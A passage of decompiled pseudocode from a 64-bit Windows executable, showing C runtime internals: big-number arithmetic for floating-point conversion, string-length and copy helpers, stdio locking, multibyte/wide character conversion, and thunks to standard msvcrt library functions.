    } while (puVar9 < puVar1);
    lVar5 = ((longlong)puVar1 + (-0x19 - (longlong)param_1) & 0xfffffffffffffffcU) + 4;
    if (puVar1 < (uint *)((longlong)param_1 + 0x19U)) {
      lVar5 = 4;
    }
    *(uint *)((longlong)puVar11 + lVar5) = uVar8;
    if (uVar8 != 0) goto LAB_140006ec2;
  }
  iVar13 = iVar7;
LAB_140006ec2:
  *(int *)(lVar4 + 0x14) = iVar13;
  FUN_1400068e0(param_1);
  return lVar4;
}



uint FUN_140006f00(longlong param_1,longlong param_2)

{
  int iVar1;
  uint *puVar2;
  uint *puVar3;
  uint uVar4;
  
  iVar1 = *(int *)(param_2 + 0x14);
  uVar4 = *(int *)(param_1 + 0x14) - iVar1;
  if (uVar4 == 0) {
    puVar2 = (uint *)(param_1 + 0x18) + iVar1;
    puVar3 = (uint *)(param_2 + 0x18 + (longlong)iVar1 * 4);
    do {
      puVar2 = puVar2 + -1;
      puVar3 = puVar3 + -1;
      if (*puVar2 != *puVar3) {
        return -(uint)(*puVar2 < *puVar3) | 1;
      }
    } while ((uint *)(param_1 + 0x18) < puVar2);
  }
  return uVar4;
}



longlong FUN_140006f50(longlong param_1,longlong param_2)

{
  int *piVar1;
  uint uVar2;
  int iVar3;
  uint *puVar4;
  longlong lVar5;
  ulonglong uVar6;
  longlong lVar7;
  longlong lVar8;
  longlong lVar9;
  uint *puVar10;
  ulonglong uVar11;
  int *piVar12;
  undefined4 uVar13;
  uint uVar14;
  uint *puVar15;
  ulonglong uVar16;
  bool bVar17;
  
  iVar3 = *(int *)(param_2 + 0x14);
  lVar8 = param_1;
  if (*(int *)(param_1 + 0x14) == iVar3) {
    puVar4 = (uint *)(param_1 + 0x18U) + iVar3;
    puVar10 = (uint *)(param_2 + 0x18 + (longlong)iVar3 * 4);
    do {
      puVar4 = puVar4 + -1;
      puVar10 = puVar10 + -1;
      if (*puVar4 != *puVar10) {
        uVar13 = 1;
        if (*puVar10 <= *puVar4) goto LAB_140006fae;
        goto LAB_140006fb9;
      }
    } while ((uint *)(param_1 + 0x18U) < puVar4);
    lVar5 = FUN_1400067e0(0);
    if (lVar5 != 0) {
      *(undefined8 *)(lVar5 + 0x14) = 1;
    }
  }
  else {
    uVar13 = 1;
    if (-1 < *(int *)(param_1 + 0x14) - iVar3) {
LAB_140006fae:
      uVar13 = 0;
      lVar8 = param_2;
      param_2 = param_1;
    }
LAB_140006fb9:
    lVar5 = FUN_1400067e0(*(int *)(param_2 + 8));
    if (lVar5 != 0) {
      *(undefined4 *)(lVar5 + 0x10) = uVar13;
      uVar14 = *(uint *)(param_2 + 0x14);
      uVar6 = (ulonglong)(int)uVar14;
      lVar9 = 0x18;
      uVar11 = 0;
      puVar4 = (uint *)(param_2 + 0x18 + uVar6 * 4);
      uVar16 = lVar8 + 0x18 + (longlong)*(int *)(lVar8 + 0x14) * 4;
      do {
        lVar7 = ((ulonglong)*(uint *)(param_2 + lVar9) - (ulonglong)*(uint *)(lVar8 + lVar9)) -
                uVar11;
        iVar3 = (int)lVar7;
        *(int *)(lVar5 + lVar9) = iVar3;
        lVar9 = lVar9 + 4;
        uVar11 = (ulonglong)((uint)((ulonglong)lVar7 >> 0x20) & 1);
      } while ((ulonglong)(lVar9 + lVar8) < uVar16);
      bVar17 = uVar16 < lVar8 + 0x19U;
      uVar16 = (uVar16 - lVar8) - 0x19 >> 2;
      lVar8 = uVar16 * 4 + 4;
      if (bVar17) {
        lVar8 = 4;
      }
      puVar15 = (uint *)(param_2 + 0x18 + lVar8);
      piVar1 = (int *)(lVar5 + 0x18 + lVar8);
      puVar10 = puVar15;
      piVar12 = piVar1;
      if (puVar15 < puVar4) {
        do {
          uVar2 = *puVar10;
          puVar10 = puVar10 + 1;
          iVar3 = (int)(uVar2 - uVar11);
          *piVar12 = iVar3;
          uVar11 = (ulonglong)((uint)(uVar2 - uVar11 >> 0x20) & 1);
          piVar12 = piVar12 + 1;
        } while (puVar10 < puVar4);
        lVar8 = (longlong)piVar1 +
                ((longlong)puVar4 + (-1 - (longlong)puVar15) & 0xfffffffffffffffcU);
      }
      else {
        lVar8 = uVar16 << 2;
        if (bVar17) {
          lVar8 = 0;
        }
        lVar8 = lVar5 + 0x18 + lVar8;
      }
      while (iVar3 == 0) {
        piVar1 = (int *)(lVar8 + -4);
        lVar8 = lVar8 + -4;
        uVar14 = (int)uVar6 - 1;
        uVar6 = (ulonglong)uVar14;
        iVar3 = *piVar1;
      }
      *(uint *)(lVar5 + 0x14) = uVar14;
    }
  }
  return lVar5;
}



ulonglong FUN_140007120(longlong param_1,int *param_2)

{
  ulonglong uVar1;
  longlong lVar2;
  uint uVar3;
  byte bVar4;
  uint uVar5;
  ulonglong uVar6;
  uint uVar7;
  
  uVar1 = param_1 + 0x18;
  lVar2 = uVar1 + (longlong)*(int *)(param_1 + 0x14) * 4;
  uVar3 = *(uint *)(lVar2 + -4);
  uVar7 = 0x1f;
  if (uVar3 != 0) {
    for (; uVar3 >> uVar7 == 0; uVar7 = uVar7 - 1) {
    }
  }
  uVar7 = uVar7 ^ 0x1f;
  *param_2 = 0x20 - uVar7;
  if ((int)uVar7 < 0xb) {
    uVar5 = 0;
    bVar4 = 0xb - (char)uVar7;
    if (uVar1 < lVar2 - 4U) {
      uVar5 = *(uint *)(lVar2 + -8) >> (bVar4 & 0x1f);
    }
    return CONCAT44(uVar3 >> (bVar4 & 0x1f),uVar3 << ((char)uVar7 + 0x15U & 0x1f) | uVar5) |
           0x3ff0000000000000;
  }
  bVar4 = (byte)(uVar7 - 0xb);
  if (uVar1 < lVar2 - 4U) {
    uVar5 = *(uint *)(lVar2 + -8);
    uVar6 = (ulonglong)uVar5;
    if (uVar7 - 0xb != 0) {
      uVar3 = uVar3 << (bVar4 & 0x1f) | uVar5 >> (0x20 - bVar4 & 0x1f);
      uVar5 = uVar5 << (bVar4 & 0x1f);
      uVar6 = (ulonglong)uVar5;
      if (uVar1 < lVar2 - 8U) {
        return CONCAT44(uVar3,uVar5 | *(uint *)(lVar2 + -0xc) >> (0x20 - bVar4 & 0x1f)) |
               0x3ff0000000000000;
      }
    }
  }
  else {
    uVar6 = 0;
    if (uVar7 != 0xb) {
      return (ulonglong)(uVar3 << (bVar4 & 0x1f) | 0x3ff00000) << 0x20;
    }
  }
  return (ulonglong)(uVar3 | 0x3ff00000) << 0x20 | uVar6;
}



longlong FUN_140007230(undefined8 param_1,int *param_2,int *param_3)

{
  uint *puVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  longlong lVar7;
  byte bVar8;
  uint uVar9;
  uint uVar10;
  
  lVar7 = FUN_1400067e0(1);
  if (lVar7 != 0) {
    uVar9 = (uint)((ulonglong)param_1 >> 0x20);
    uVar10 = uVar9 & 0xfffff;
    uVar9 = uVar9 >> 0x14 & 0x7ff;
    if (uVar9 != 0) {
      uVar10 = uVar10 | 0x100000;
    }
    uVar5 = (uint)param_1;
    if (uVar5 == 0) {
      iVar6 = 1;
      iVar3 = 0;
      for (uVar5 = uVar10; (uVar5 & 1) == 0; uVar5 = uVar5 >> 1 | 0x80000000) {
        iVar3 = iVar3 + 1;
      }
      *(undefined4 *)(lVar7 + 0x14) = 1;
      iVar2 = iVar3 + 0x20;
      *(uint *)(lVar7 + 0x18) = uVar10 >> ((byte)iVar3 & 0x1f);
    }
    else {
      iVar2 = 0;
      for (uVar4 = uVar5; (uVar4 & 1) == 0; uVar4 = uVar4 >> 1 | 0x80000000) {
        iVar2 = iVar2 + 1;
      }
      bVar8 = (byte)iVar2;
      uVar5 = uVar5 >> (bVar8 & 0x1f);
      if (iVar2 != 0) {
        uVar5 = uVar5 | uVar10 << (0x20 - bVar8 & 0x1f);
        uVar10 = uVar10 >> (bVar8 & 0x1f);
      }
      *(uint *)(lVar7 + 0x18) = uVar5;
      iVar6 = 2 - (uint)(uVar10 == 0);
      *(uint *)(lVar7 + 0x1c) = uVar10;
      *(int *)(lVar7 + 0x14) = iVar6;
    }
    if (uVar9 != 0) {
      *param_2 = (uVar9 - 0x433) + iVar2;
      *param_3 = 0x35 - iVar2;
      return lVar7;
    }
    puVar1 = (uint *)(lVar7 + 0x14 + (longlong)iVar6 * 4);
    uVar10 = 0x1f;
    if (*puVar1 != 0) {
      for (; *puVar1 >> uVar10 == 0; uVar10 = uVar10 - 1) {
      }
    }
    *param_2 = iVar2 + -0x432;
    *param_3 = iVar6 * 0x20 - (uVar10 ^ 0x1f);
  }
  return lVar7;
}



void FUN_140007350(char *param_1,char *param_2)

{
  char cVar1;
  
  cVar1 = *param_2;
  *param_1 = cVar1;
  while (cVar1 != '\0') {
    param_2 = param_2 + 1;
    cVar1 = *param_2;
    param_1 = param_1 + 1;
    *param_1 = cVar1;
  }
  return;
}



ulonglong FUN_140007380(char *param_1,ulonglong param_2)

{
  char *pcVar1;
  ulonglong uVar2;
  
  uVar2 = 0;
  pcVar1 = param_1;
  if (param_2 != 0) {
    do {
      if (*pcVar1 == '\0') {
        return uVar2;
      }
      pcVar1 = pcVar1 + 1;
      uVar2 = (longlong)pcVar1 - (longlong)param_1;
    } while (uVar2 < param_2);
  }
  return uVar2;
}



longlong FUN_1400073b0(longlong param_1,longlong param_2)

{
  longlong lVar1;
  
  lVar1 = 0;
  if (param_2 != 0) {
    do {
      if (*(short *)(param_1 + lVar1 * 2) == 0) {
        return param_2;
      }
      lVar1 = lVar1 + 1;
    } while (param_2 != lVar1);
  }
  return param_2;
}



undefined * FUN_1400073e0(void)

{
  return _fmode_exref;
}



undefined * FUN_1400073f0(void)

{
  return _commode_exref;
}



void FUN_140007400(FILE *param_1)

{
  FILE *pFVar1;
  
  pFVar1 = FUN_140007500(0);
  if (pFVar1 <= param_1) {
    pFVar1 = FUN_140007500(0x13);
    if (param_1 <= pFVar1) {
      pFVar1 = FUN_140007500(0);
      _lock((int)((longlong)param_1 - (longlong)pFVar1 >> 4) * -0x55555555 + 0x10);
      param_1->_flag = param_1->_flag | 0x8000;
      return;
    }
  }
                    // WARNING: Could not recover jumptable at 0x000140007433. Too many branches
                    // WARNING: Treating indirect jump as call
  EnterCriticalSection((LPCRITICAL_SECTION)(param_1 + 1));
  return;
}



void FUN_140007470(FILE *param_1)

{
  FILE *pFVar1;
  
  pFVar1 = FUN_140007500(0);
  if (pFVar1 <= param_1) {
    pFVar1 = FUN_140007500(0x13);
    if (param_1 <= pFVar1) {
      param_1->_flag = param_1->_flag & 0xffff7fff;
      pFVar1 = FUN_140007500(0);
      _unlock((int)((longlong)param_1 - (longlong)pFVar1 >> 4) * -0x55555555 + 0x10);
      return;
    }
  }
                    // WARNING: Could not recover jumptable at 0x0001400074a3. Too many branches
                    // WARNING: Treating indirect jump as call
  LeaveCriticalSection((LPCRITICAL_SECTION)(param_1 + 1));
  return;
}



undefined8 FUN_1400074e0(void)

{
  return DAT_14000cb60;
}



undefined8 FUN_1400074f0(undefined8 param_1)

{
  undefined8 uVar1;
  
  uVar1 = DAT_14000cb60;
  LOCK();
  DAT_14000cb60 = param_1;
  UNLOCK();
  return uVar1;
}



FILE * FUN_140007500(uint param_1)

{
  FILE *pFVar1;
  
  pFVar1 = __iob_func();
  return pFVar1 + param_1;
}



int FUN_140007530(LPSTR param_1,WCHAR param_2,UINT param_3,int param_4)

{
  int iVar1;
  int *piVar2;
  WCHAR local_res10 [12];
  BOOL local_c;
  
  local_res10[0] = param_2;
  if (param_3 == 0) {
    if (0xff < (ushort)param_2) {
LAB_1400075a0:
      piVar2 = _errno();
      *piVar2 = 0x2a;
      return -1;
    }
    *param_1 = (CHAR)param_2;
    iVar1 = 1;
  }
  else {
    local_c = 0;
    iVar1 = WideCharToMultiByte(param_3,0,local_res10,1,param_1,param_4,(LPCSTR)0x0,&local_c);
    if ((iVar1 == 0) || (local_c != 0)) goto LAB_1400075a0;
  }
  return iVar1;
}



longlong FUN_1400075c0(LPSTR param_1,WCHAR param_2)

{
  int iVar1;
  UINT UVar2;
  CHAR local_2d [13];
  
  if (param_1 == (LPSTR)0x0) {
    param_1 = local_2d;
  }
  iVar1 = ___mb_cur_max_func();
  UVar2 = ___lc_codepage_func();
  iVar1 = FUN_140007530(param_1,param_2,UVar2,iVar1);
  return (longlong)iVar1;
}



ulonglong FUN_140007610(LPSTR param_1,undefined8 *param_2,ulonglong param_3)

{
  UINT UVar1;
  int iVar2;
  int iVar3;
  WCHAR *pWVar4;
  ulonglong uVar5;
  CHAR local_4d [13];
  
  uVar5 = 0;
  UVar1 = ___lc_codepage_func();
  iVar2 = ___mb_cur_max_func();
  pWVar4 = (WCHAR *)*param_2;
  if (pWVar4 != (WCHAR *)0x0) {
    if (param_1 == (LPSTR)0x0) {
      while (iVar3 = FUN_140007530(local_4d,*pWVar4,UVar1,iVar2), 0 < iVar3) {
        uVar5 = uVar5 + (longlong)iVar3;
        if (local_4d[iVar3 + -1] == '\0') {
          return uVar5 - 1;
        }
        pWVar4 = pWVar4 + 1;
      }
LAB_140007693:
      uVar5 = 0xffffffffffffffff;
    }
    else {
      if (param_3 != 0) {
        do {
          iVar3 = FUN_140007530(param_1,*pWVar4,UVar1,iVar2);
          if (iVar3 < 1) goto LAB_140007693;
          param_1 = param_1 + iVar3;
          uVar5 = uVar5 + (longlong)iVar3;
          if (param_1[-1] == '\0') {
            *param_2 = 0;
            return uVar5 - 1;
          }
          pWVar4 = pWVar4 + 1;
        } while (uVar5 < param_3);
      }
      *param_2 = pWVar4;
    }
  }
  return uVar5;
}



undefined8
FUN_140007720(LPWSTR param_1,byte *param_2,longlong param_3,byte *param_4,UINT param_5,uint param_6)

{
  byte TestChar;
  uint uVar1;
  char cVar2;
  BOOL BVar3;
  int iVar4;
  int *piVar5;
  undefined4 local_1c;
  
  if (param_2 == (byte *)0x0) {
    return 0;
  }
  if (param_3 == 0) {
    return 0xfffffffe;
  }
  local_1c = *(undefined4 *)param_4;
  TestChar = *param_2;
  param_4[0] = 0;
  param_4[1] = 0;
  param_4[2] = 0;
  param_4[3] = 0;
  if (TestChar == 0) {
    *param_1 = L'\0';
    return 0;
  }
  if (param_6 < 2) {
LAB_1400077d0:
    if (param_5 == 0) {
      *param_1 = (ushort)*param_2;
      return 1;
    }
    iVar4 = MultiByteToWideChar(param_5,8,(LPCSTR)param_2,1,param_1,1);
    if (iVar4 != 0) {
      return 1;
    }
  }
  else {
    cVar2 = (char)local_1c;
    if (cVar2 == '\0') {
      BVar3 = IsDBCSLeadByteEx(param_5,TestChar);
      if (BVar3 == 0) goto LAB_1400077d0;
      if (param_3 == 1) {
        *param_4 = *param_2;
        return 0xfffffffe;
      }
    }
    else {
      uVar1 = (uint)local_1c >> 0x10;
      local_1c._2_2_ = (undefined2)uVar1;
      local_1c._0_2_ = CONCAT11(TestChar,cVar2);
      param_2 = (byte *)&local_1c;
    }
    iVar4 = MultiByteToWideChar(param_5,8,(LPCSTR)param_2,2,param_1,1);
    if (iVar4 != 0) {
      return 2;
    }
  }
  piVar5 = _errno();
  *piVar5 = 0x2a;
  return 0xffffffff;
}



longlong FUN_140007870(LPWSTR param_1,byte *param_2,longlong param_3,byte *param_4)

{
  uint uVar1;
  UINT UVar2;
  undefined8 uVar3;
  byte *pbVar4;
  WCHAR local_3a [5];
  
  local_3a[0] = L'\0';
  if (param_1 == (LPWSTR)0x0) {
    param_1 = local_3a;
  }
  uVar1 = ___mb_cur_max_func();
  UVar2 = ___lc_codepage_func();
  pbVar4 = &DAT_14000cb78;
  if (param_4 != (byte *)0x0) {
    pbVar4 = param_4;
  }
  uVar3 = FUN_140007720(param_1,param_2,param_3,pbVar4,UVar2,uVar1);
  return (longlong)(int)uVar3;
}



ulonglong FUN_1400078e0(LPWSTR param_1,longlong *param_2,ulonglong param_3,byte *param_4)

{
  UINT UVar1;
  uint uVar2;
  int iVar3;
  undefined8 uVar4;
  byte *pbVar5;
  ulonglong uVar6;
  WCHAR local_4a [5];
  
  if (param_4 == (byte *)0x0) {
    param_4 = &DAT_14000cb74;
  }
  UVar1 = ___lc_codepage_func();
  uVar2 = ___mb_cur_max_func();
  if ((param_2 == (longlong *)0x0) || (pbVar5 = (byte *)*param_2, pbVar5 == (byte *)0x0)) {
    uVar6 = 0;
  }
  else if (param_1 == (LPWSTR)0x0) {
    uVar6 = 0;
    local_4a[0] = L'\0';
    while( true ) {
      uVar4 = FUN_140007720(local_4a,pbVar5 + uVar6,(ulonglong)uVar2,param_4,UVar1,uVar2);
      if ((int)uVar4 < 1) break;
      pbVar5 = (byte *)*param_2;
      uVar6 = uVar6 + (longlong)(int)uVar4;
    }
  }
  else {
    uVar6 = 0;
    if (param_3 != 0) {
      do {
        uVar4 = FUN_140007720(param_1,pbVar5,param_3 - uVar6,param_4,UVar1,uVar2);
        iVar3 = (int)uVar4;
        if (iVar3 < 1) {
          if (param_3 <= uVar6) {
            return uVar6;
          }
          if (iVar3 == 0) {
            *param_2 = 0;
            return uVar6;
          }
          return uVar6;
        }
        param_1 = param_1 + 1;
        uVar6 = uVar6 + (longlong)iVar3;
        pbVar5 = (byte *)(*param_2 + (longlong)iVar3);
        *param_2 = (longlong)pbVar5;
      } while (uVar6 < param_3);
    }
  }
  return uVar6;
}



longlong FUN_140007a00(byte *param_1,longlong param_2,byte *param_3)

{
  uint uVar1;
  UINT UVar2;
  undefined8 uVar3;
  WCHAR local_2a;
  
  local_2a = L'\0';
  uVar1 = ___mb_cur_max_func();
  UVar2 = ___lc_codepage_func();
  if (param_3 == (byte *)0x0) {
    param_3 = &DAT_14000cb70;
  }
  uVar3 = FUN_140007720(&local_2a,param_1,param_2,param_3,UVar2,uVar1);
  return (longlong)(int)uVar3;
}



UINT __cdecl ___lc_codepage_func(void)

{
  UINT UVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007a78. Too many branches
                    // WARNING: Treating indirect jump as call
  UVar1 = ___lc_codepage_func();
  return UVar1;
}



int __cdecl ___mb_cur_max_func(void)

{
  int iVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007a80. Too many branches
                    // WARNING: Treating indirect jump as call
  iVar1 = ___mb_cur_max_func();
  return iVar1;
}



void __getmainargs(void)

{
                    // WARNING: Could not recover jumptable at 0x000140007a88. Too many branches
                    // WARNING: Treating indirect jump as call
  __getmainargs();
  return;
}



FILE * __cdecl __iob_func(void)

{
  FILE *pFVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007a90. Too many branches
                    // WARNING: Treating indirect jump as call
  pFVar1 = __iob_func();
  return pFVar1;
}



void __cdecl __set_app_type(int param_1)

{
                    // WARNING: Could not recover jumptable at 0x000140007a98. Too many branches
                    // WARNING: Treating indirect jump as call
  __set_app_type(param_1);
  return;
}



void __setusermatherr(void)

{
                    // WARNING: Could not recover jumptable at 0x000140007aa0. Too many branches
                    // WARNING: Treating indirect jump as call
  __setusermatherr();
  return;
}



void __cdecl _amsg_exit(int param_1)

{
                    // WARNING: Could not recover jumptable at 0x000140007aa8. Too many branches
                    // WARNING: Treating indirect jump as call
  _amsg_exit(param_1);
  return;
}



void __cdecl _cexit(void)

{
                    // WARNING: Could not recover jumptable at 0x000140007ab0. Too many branches
                    // WARNING: Treating indirect jump as call
  _cexit();
  return;
}



int * __cdecl _errno(void)

{
  int *piVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007ab8. Too many branches
                    // WARNING: Treating indirect jump as call
  piVar1 = _errno();
  return piVar1;
}



void _initterm(void)

{
                    // WARNING: Could not recover jumptable at 0x000140007ac0. Too many branches
                    // WARNING: Treating indirect jump as call
  _initterm();
  return;
}



void __cdecl _lock(int _File)

{
                    // WARNING: Could not recover jumptable at 0x000140007ac8. Too many branches
                    // WARNING: Treating indirect jump as call
  _lock(_File);
  return;
}



_onexit_t __cdecl _onexit(_onexit_t _Func)

{
  _onexit_t p_Var1;
  
                    // WARNING: Could not recover jumptable at 0x000140007ad0. Too many branches
                    // WARNING: Treating indirect jump as call
  p_Var1 = _onexit(_Func);
  return p_Var1;
}



void __cdecl _unlock(int _File)

{
                    // WARNING: Could not recover jumptable at 0x000140007ad8. Too many branches
                    // WARNING: Treating indirect jump as call
  _unlock(_File);
  return;
}



void __cdecl abort(void)

{
                    // WARNING: Could not recover jumptable at 0x000140007ae0. Too many branches
                    // WARNING: Subroutine does not return
                    // WARNING: Treating indirect jump as call
  abort();
  return;
}



void * __cdecl calloc(size_t _Count,size_t _Size)

{
  void *pvVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007ae8. Too many branches
                    // WARNING: Treating indirect jump as call
  pvVar1 = calloc(_Count,_Size);
  return pvVar1;
}



void __cdecl exit(int _Code)

{
                    // WARNING: Could not recover jumptable at 0x000140007af0. Too many branches
                    // WARNING: Subroutine does not return
                    // WARNING: Treating indirect jump as call
  exit(_Code);
  return;
}



int __cdecl fprintf(FILE *_File,char *_Format,...)

{
  int iVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007af8. Too many branches
                    // WARNING: Treating indirect jump as call
  iVar1 = fprintf(_File,_Format);
  return iVar1;
}



int __cdecl fputc(int _Ch,FILE *_File)

{
  int iVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007b00. Too many branches
                    // WARNING: Treating indirect jump as call
  iVar1 = fputc(_Ch,_File);
  return iVar1;
}



void __cdecl free(void *_Memory)

{
                    // WARNING: Could not recover jumptable at 0x000140007b08. Too many branches
                    // WARNING: Treating indirect jump as call
  free(_Memory);
  return;
}



size_t __cdecl fwrite(void *_Str,size_t _Size,size_t _Count,FILE *_File)

{
  size_t sVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007b10. Too many branches
                    // WARNING: Treating indirect jump as call
  sVar1 = fwrite(_Str,_Size,_Count,_File);
  return sVar1;
}



lconv * __cdecl localeconv(void)

{
  lconv *plVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007b18. Too many branches
                    // WARNING: Treating indirect jump as call
  plVar1 = localeconv();
  return plVar1;
}



void * __cdecl malloc(size_t _Size)

{
  void *pvVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007b20. Too many branches
                    // WARNING: Treating indirect jump as call
  pvVar1 = malloc(_Size);
  return pvVar1;
}



void * __cdecl memcpy(void *_Dst,void *_Src,size_t _Size)

{
  void *pvVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007b28. Too many branches
                    // WARNING: Treating indirect jump as call
  pvVar1 = memcpy(_Dst,_Src,_Size);
  return pvVar1;
}



void * __cdecl memset(void *_Dst,int _Val,size_t _Size)

{
  void *pvVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007b30. Too many branches
                    // WARNING: Treating indirect jump as call
  pvVar1 = memset(_Dst,_Val,_Size);
  return pvVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

void signal(int param_1)

{
                    // WARNING: Could not recover jumptable at 0x000140007b38. Too many branches
                    // WARNING: Treating indirect jump as call
  signal(param_1);
  return;
}



char * __cdecl strerror(int param_1)

{
  char *pcVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007b40. Too many branches
                    // WARNING: Treating indirect jump as call
  pcVar1 = strerror(param_1);
  return pcVar1;
}



size_t __cdecl strlen(char *_Str)

{
  size_t sVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007b48. Too many branches
                    // WARNING: Treating indirect jump as call
  sVar1 = strlen(_Str);
  return sVar1;
}



int __cdecl strncmp(char *_Str1,char *_Str2,size_t _MaxCount)

{
  int iVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007b50. Too many branches
                    // WARNING: Treating indirect jump as call
  iVar1 = strncmp(_Str1,_Str2,_MaxCount);
  return iVar1;
}



int __cdecl vfprintf(FILE *_File,char *_Format,va_list _ArgList)

{
  int iVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007b58. Too many branches
                    // WARNING: Treating indirect jump as call
  iVar1 = vfprintf(_File,_Format,_ArgList);
  return iVar1;
}



size_t __cdecl wcslen(wchar_t *_Str)

{
  size_t sVar1;
  
                    // WARNING: Could not recover jumptable at 0x000140007b60. Too many branches
                    // WARNING: Treating indirect jump as call
  sVar1 = wcslen(_Str);
  return sVar1;
}



void thunk_FUN_140001460(void)

{
  FUN_140001440(FUN_140001470);
  return;
}


